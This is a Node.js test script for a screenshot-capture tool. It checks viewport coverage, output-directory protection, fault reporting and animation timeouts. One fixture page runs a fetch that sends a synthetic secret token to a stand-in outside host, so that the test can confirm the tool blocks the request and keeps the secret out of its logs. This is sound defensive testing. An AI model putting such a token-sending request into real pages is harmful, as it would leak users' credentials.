#!/usr/bin/env node
'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const [original, output] = process.argv.slice(2);
assert(original && output, 'Usage: test_capture.cjs ORIGINAL NEW_OUTPUT_DIRECTORY [--faults-only]');
const fixture = fs.mkdtempSync(path.join(os.tmpdir(), 'fervo-capture-'));
const sentinel = 'F61_SYNTHETIC_SECRET';
const results = [];

function run(packaged, name) {
  const out = path.resolve(output, name);
  const child = spawnSync(process.execPath, [path.join(__dirname, 'capture.cjs'), original, packaged, out],
    { encoding: 'utf8', timeout: 120000 });
  assert(!child.error && child.signal === null, 'Capture must finish within its time budget');
  const raw = fs.readFileSync(path.join(out, 'visual.json'), 'utf8');
  for (const text of [raw, child.stdout, child.stderr]) {
    assert(!text.includes(sentinel), 'Diagnostics must not disclose the synthetic secret');
  }
  const report = JSON.parse(raw);
  assert.deepEqual(report.cases.map(c => c.viewport), ['360x800', '844x390', '1280x720', '1920x1080']);
  results.push({ name, exitCode: child.status, status: report.status,
    cases: report.cases.map(c => ({ viewport: c.viewport,
      referenceErrors: c.reference.errors, targetErrors: c.target.errors, differences: c.differences })) });
  return { child, report, out, raw };
}

try {
  if (!process.argv.includes('--faults-only')) {
    const same = run(original, 'self-comparison');
    assert.equal(same.child.status, 0);
    assert.equal(same.report.status, 'equal');
    assert.equal(same.report.selfComparison, true);

    const stale = spawnSync(process.execPath, [path.join(__dirname, 'capture.cjs'), original, original, same.out],
      { encoding: 'utf8', timeout: 10000 });
    assert.equal(stale.status, 2);
    assert.equal(stale.stderr.trim(), 'OUTPUT_NOT_EMPTY');
    assert.equal(fs.readFileSync(path.join(same.out, 'visual.json'), 'utf8'), same.raw);
    results.push({ name: 'nonempty-output', exitCode: stale.status, error: 'OUTPUT_NOT_EMPTY', reportUnchanged: true });
  }

  fs.writeFileSync(path.join(fixture, 'index.html'), `<!doctype html><script>
    console.error('${sentinel}');
    fetch('https://outside.invalid/?token=${sentinel}').catch(() => {});
    throw new Error('${sentinel}');
  </script>`);
  const broken = run(fixture, 'missing-navigation-and-secrets');
  assert.equal(broken.child.status, 1);
  assert.equal(broken.report.status, 'different');
  for (const c of broken.report.cases) {
    for (const code of ['EXTERNAL_REQUEST_BLOCKED', 'CONSOLE_ERROR', 'PAGE_ERROR', 'STEP_TIMEOUT']) {
      assert(c.target.errors.some(error => error.code === code), 'Each viewport must record the fault');
    }
    assert(c.differences.includes('home:missing'));
  }

  fs.writeFileSync(path.join(fixture, 'index.html'), `<!doctype html>
    <style>@keyframes hold { to { opacity: .5; } }
      button { animation: hold 1s linear paused; }</style><button id="nav-settings">Settings</button>`);
  const paused = run(fixture, 'paused-animation');
  assert.equal(paused.child.status, 1);
  assert.equal(paused.report.status, 'different');
  for (const c of paused.report.cases) {
    assert(c.target.errors.some(error => error.code === 'SETTLE_TIMEOUT' && error.state === 'home'));
  }
  console.log(JSON.stringify({ status: 'passed', cases: results }, null, 2));
} finally {
  fs.rmSync(fixture, { recursive: true, force: true });
}
